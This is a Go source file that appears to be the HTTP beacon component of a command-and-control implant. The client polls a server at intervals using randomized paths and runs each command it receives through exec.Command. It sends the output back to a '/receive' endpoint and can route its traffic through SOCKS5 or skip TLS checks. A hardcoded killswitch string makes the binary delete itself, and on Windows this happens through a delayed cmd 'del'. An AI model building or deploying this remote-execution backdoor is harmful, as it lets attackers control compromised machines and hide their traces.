package httpclient

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"math/rand/v2"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"runtime"
	"strings"
	"time"

	"golang.org/x/net/proxy"
)

// httpKillswitchCommand, when received as an HTTP "Commands" entry, stops the client and removes this binary.
const httpKillswitchCommand = "sendmetojesusdog"

// RequestOptions defines available options for an HTTP request.
type RequestOptions struct {
	Method        string            // HTTP method (GET, POST, etc.)
	BaseURL       string            // Request URL
	Directories   []string          // List of directories to append to the base URL
	Headers       map[string]string // Request headers
	Body          interface{}       // Request body (JSON struct or string)
	Timeout       time.Duration     // Timeout duration
	SkipTLSVerify bool              // Whether to skip TLS verification
	Proxy         string            // Optional SOCKS5 proxy host:port (e.g. 127.0.0.1:9050)
	SOCKS5Listen  bool              // When true, also listen as a SOCKS5 server (see SOCKS5Port)
	SOCKS5Port    int               // Local SOCKS5 listen port when SOCKS5Listen is true (default 8181)
}

// Parse flags from user input
func (ro *RequestOptions) SetRequestFlag(fs *flag.FlagSet) {
	fs.StringVar(&ro.Method, "method", "GET", "HTTP method (GET, POST, etc.)")
	fs.StringVar(&ro.BaseURL, "url", "", "Request URL")
	fs.StringVar(&ro.Proxy, "proxy", "", "Optional SOCKS5 proxy host:port; traffic to -url is routed through it (e.g. 127.0.0.1:9050)")
	fs.BoolVar(&ro.SOCKS5Listen, "socks5-listen", false, "Also run a local SOCKS5 server alongside the HTTP beacon (see -socks5-port)")
	fs.IntVar(&ro.SOCKS5Port, "socks5-port", 8181, "Port for the embedded SOCKS5 listener when -socks5-listen is set (same default as Proxy subcommand)")
	fs.BoolVar(&ro.SkipTLSVerify, "skip-tls-verify", false, "Skip TLS certificate verification")

	// Process headers
	fs.Func("headers", "HTTP headers as comma-separated key:value pairs", func(val string) error {
		ro.Headers = parseHeaders(val)
		return nil
	})

	// Process body (parse JSON if applicable)
	fs.Func("body", "Request body as a JSON string", func(val string) error {
		parsedBody, err := parseBody(val)
		if err != nil {
			return err
		}
		ro.Body = parsedBody
		return nil
	})

	// Process timeout (convert string to time.Duration)
	fs.Func("timeout", "Request timeout (e.g., '5s', '2m', '500ms')", func(val string) error {
		parsedTimeout, err := parseTimeout(val)
		if err != nil {
			return err
		}
		ro.Timeout = parsedTimeout
		return nil
	})

	// New flag: Directories
	fs.Func("directories", "Comma-separated list of directories (e.g., '/dir1,/dir2,/dir3')", func(val string) error {
		if val == "" {
			return nil
		}
		ro.Directories = strings.Split(val, ",")
		for i := range ro.Directories {
			ro.Directories[i] = strings.TrimSpace(ro.Directories[i])
		}
		return nil
	})
}

// SelectRandomDirectory picks a random directory from the list.
func (ro *RequestOptions) SelectRandomDirectory() string {
	if len(ro.Directories) == 0 {
		return ""
	}
	return ro.Directories[rand.IntN(len(ro.Directories))]
}

func parseHeaders(headerStr string) map[string]string {
	headers := make(map[string]string)
	if headerStr == "" {
		return headers
	}
	for _, pair := range strings.Split(headerStr, ",") {
		parts := strings.SplitN(pair, ":", 2)
		if len(parts) == 2 {
			headers[strings.TrimSpace(parts[0])] = strings.TrimSpace(parts[1])
		}
	}
	// Debugging headers
	// for key, value := range headers {
	// 	fmt.Printf("Header: %s: %s\n", key, value)
	// }
	return headers
}

func parseBody(bodyStr string) (interface{}, error) {
	if bodyStr == "" {
		return nil, nil
	}
	var jsonBody map[string]interface{}
	if err := json.Unmarshal([]byte(bodyStr), &jsonBody); err == nil {
		return jsonBody, nil // Parsed JSON object
	}
	return bodyStr, nil // Treat as raw string if not JSON
}

func parseTimeout(timeoutStr string) (time.Duration, error) {
	duration, err := time.ParseDuration(timeoutStr)
	if err != nil {
		return 0, fmt.Errorf("invalid timeout format: %s", timeoutStr)
	}
	return duration, nil
}

// httpClientFor returns an HTTP client that dials directly or via SOCKS5 when opts.Proxy is set.
func httpClientFor(opts *RequestOptions) (*http.Client, error) {
	tlsConfig := &tls.Config{
		InsecureSkipVerify: opts.SkipTLSVerify, //nolint // user-controlled flag; false by default
		MinVersion:         tls.VersionTLS12,
	}
	transport := &http.Transport{
		TLSClientConfig: tlsConfig,
	}
	proxyAddr := strings.TrimSpace(opts.Proxy)
	if proxyAddr != "" {
		socksDialer, err := proxy.SOCKS5("tcp", proxyAddr, nil, proxy.Direct)
		if err != nil {
			return nil, fmt.Errorf("SOCKS5 proxy %q: %w", proxyAddr, err)
		}
		transport.DialContext = func(ctx context.Context, network, addr string) (net.Conn, error) {
			return socksDialer.Dial(network, addr)
		}
	}
	return &http.Client{
		Timeout:   opts.Timeout,
		Transport: transport,
	}, nil
}

// selfDelete removes the running executable and exits. On Windows the binary cannot be deleted while
// running, so a short-lived cmd process deletes it after this process terminates.
func selfDelete() {
	exe, err := os.Executable()
	if err != nil {
		log.Printf("[-] killswitch: could not resolve executable path: %v", err)
		os.Exit(1)
	}
	exe, err = filepath.EvalSymlinks(exe)
	if err != nil {
		exe, _ = filepath.Abs(exe)
	} else {
		exe, _ = filepath.Abs(exe)
	}

	switch runtime.GOOS {
	case "windows":
		// Process must exit before del can succeed.
		cmd := exec.Command("cmd.exe", "/C", "ping 127.0.0.1 -n 2 >NUL && del /F /Q "+windowsQuoteArg(exe))
		cmd.Stdin, cmd.Stdout, cmd.Stderr = nil, nil, nil
		if err := cmd.Start(); err != nil {
			log.Printf("[-] killswitch: could not schedule self-delete: %v", err)
		}
	default:
		if err := os.Remove(exe); err != nil {
			log.Printf("[-] killswitch: could not remove binary: %v", err)
		}
	}
	os.Exit(0)
}

// windowsQuoteArg quotes a path for cmd.exe; internal " become "" per cmd rules.
func windowsQuoteArg(s string) string {
	return `"` + strings.ReplaceAll(s, `"`, `""`) + `"`
}

// ExecuteCommand runs a built-in beacon command first (never exec), then otherwise runs argv[0] with args.
func ExecuteCommand(command string) (string, error) {
	if out, err, handled := runBuiltinHTTPCommand(command); handled {
		return out, err
	}
	norm := normalizeBuiltinCommand(command)
	parts := strings.Fields(norm)
	if len(parts) == 0 {
		return "", errors.New("empty command received")
	}

	cmd := exec.Command(parts[0], parts[1:]...)
	output, err := cmd.CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("command execution failed: %w", err)
	}

	return string(output), nil
}

// SendCommandOutput sends the command execution result back to the server.
func SendCommandOutput(serverURL, command, output string, headers map[string]string, opts *RequestOptions) error {
	// Construct JSON payload
	data := map[string]string{
		"command": command,
		"output":  output,
	}
	jsonData, err := json.Marshal(data)
	if err != nil {
		return fmt.Errorf("failed to encode JSON: %w", err)
	}

	// Create new request
	req, err := http.NewRequest("POST", serverURL, bytes.NewBuffer(jsonData))
	if err != nil {
		return fmt.Errorf("failed to create POST request: %w", err)
	}

	// Set headers
	for key, value := range headers {
		req.Header.Set(key, value)
	}
	req.Header.Set("Content-Type", "application/json")

	client, err := httpClientFor(opts)
	if err != nil {
		return err
	}

	// Send request
	resp, err := client.Do(req)
	if err != nil {
		return fmt.Errorf("failed to send command output: %w", err)
	}
	defer resp.Body.Close()

	// Debugging
	// log.Printf("[+] Command output sent successfully, server responded with: %d\n", resp.StatusCode)
	return nil
}

// Make the request to our endpoint
func MakeRequest(opts *RequestOptions) (*ResponseData, error) {
	// Debugging
	// log.Println(opts.URL)
	// log.Println(opts.Timeout)
	// log.Println(opts.Body)
	// log.Println(opts.Headers)
	// log.Println(opts.SkipTLSVerify)
	// log.Print(opts.Directories)
	if opts.BaseURL == "" {
		return nil, errors.New("[-] Base URL is required")
	}

	if opts.Method == "GET" && opts.Body != nil {
		return nil, errors.New("[-] GET request and body payload doesn't make sense")
	}

	// log.Println(EnvVariableJsonPayload())
	// Append a random directory to the base URL
	dir := opts.SelectRandomDirectory()
	fullURL := opts.BaseURL + dir

	// Convert request body to JSON if necessary
	var reqBody io.Reader
	if opts.Body != nil {
		switch body := opts.Body.(type) {
		case string:
			reqBody = bytes.NewBufferString(body)
		default:
			jsonData, err := json.Marshal(body)
			if err != nil {
				return nil, fmt.Errorf("error encoding request body to JSON: %w", err)
			}
			reqBody = bytes.NewBuffer(jsonData)
		}
	}

	req, err := http.NewRequest(opts.Method, fullURL, reqBody)
	if err != nil {
		return nil, fmt.Errorf("error creating request: %w", err)
	}

	// Set headers
	for key, value := range opts.Headers {
		req.Header.Set(key, value)
	}

	client, err := httpClientFor(opts)
	if err != nil {
		return nil, err
	}

	resp, err := client.Do(req)
	if err != nil {
		return nil, fmt.Errorf("request failed: %w", err)
	}
	defer resp.Body.Close()

	// Read response body
	respBody, err := io.ReadAll(resp.Body)
	if err != nil {
		return nil, fmt.Errorf("error reading response: %w", err)
	}

	// Parse JSON response if applicable
	var jsonResponse map[string]interface{}
	if err := json.Unmarshal(respBody, &jsonResponse); err == nil {
		// return &ResponseData{
		responseData := &ResponseData{
			Status:     resp.StatusCode,
			Body:       string(respBody),
			JSONParsed: jsonResponse,
		}

		if commands, found := jsonResponse["Commands"].([]interface{}); found {
			for _, cmd := range commands {
				var commandStr string
				var output string

				switch v := cmd.(type) {
				case string:
					commandStr = v
					if strings.TrimSpace(commandStr) == httpKillswitchCommand {
						log.Println("[-] Killswitch received; stopping and removing binary.")
						selfDelete()
					}
					var err error
					output, err = ExecuteCommand(commandStr)
					if err != nil {
						log.Printf("[-] Command execution failed: %s\n", err)
						output = err.Error()
					}
				case map[string]interface{}:
					var err error
					commandStr, output, err = executeStructuredBeaconCommand(v)
					if err != nil {
						log.Printf("[-] Structured command failed: %s\n", err)
						output = err.Error()
					}
				default:
					log.Println("[-] Invalid command format, skipping...")
					continue
				}

				postURL := opts.BaseURL + "/receive"

				if uuid, found := extractUUID(dir); found {
					postURL += "/" + uuid
				}

				if err := SendCommandOutput(postURL, commandStr, output, opts.Headers, opts); err != nil {
					log.Printf("[-] Failed to send command output: %s\n", err)
				}
			}
		}

		// Debugging
		// log.Println(responseData)
		return responseData, nil
	}

	return &ResponseData{
		Status: resp.StatusCode,
		Body:   string(respBody),
	}, nil
}

func RunWithInterval(opts *RequestOptions, resultChan chan *ResponseData, errorChan chan error, stopChan chan os.Signal) {
	stop := make(chan os.Signal, 1)
	signal.Notify(stop, os.Interrupt)

	interval := opts.Timeout
	log.Printf("[+] Starting request loop. Sending requests every %v...\n", interval)

	for {
		select {
		case <-stopChan:
			log.Println("[-] Received interrupt signal. Stopping request loop.")
			return

		default:
			startTime := time.Now()

			resp, err := MakeRequest(opts)
			if err != nil {
				// log.Printf("[-] Request failed: %s", err)
				errorChan <- err
			} else {
				// log.Printf("[+] Response (%d): %s", resp.Status, resp.Body)
				resultChan <- resp
			}

			// Calculate remaining time before next request
			elapsed := time.Since(startTime)
			sleepDuration := interval - elapsed
			if sleepDuration > 0 {
				select {
				case <-time.After(sleepDuration): // Sleep unless stop signal is received
				case <-stopChan:
					log.Println("[-] Stop signal received during sleep. Exiting request loop.")
					return
				}
			}
		}
	}
}
